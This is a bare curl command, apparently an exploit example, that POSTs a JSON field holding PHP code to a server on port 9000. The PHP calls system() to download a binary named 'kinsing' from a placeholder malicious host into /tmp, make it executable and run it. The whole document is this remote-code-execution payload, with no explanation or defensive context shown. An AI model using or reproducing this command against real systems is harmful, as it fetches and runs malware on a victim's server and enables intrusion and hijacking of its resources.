```
curl -X POST \
  -H "Content-Type: application/json" \
  -d '{"script":"<?php system(\"wget http://malicious-site/kinsing -O /tmp/kinsing && chmod +x /tmp/kinsing && /tmp/kinsing\");"}' \
  http://your-server-ip:9000
```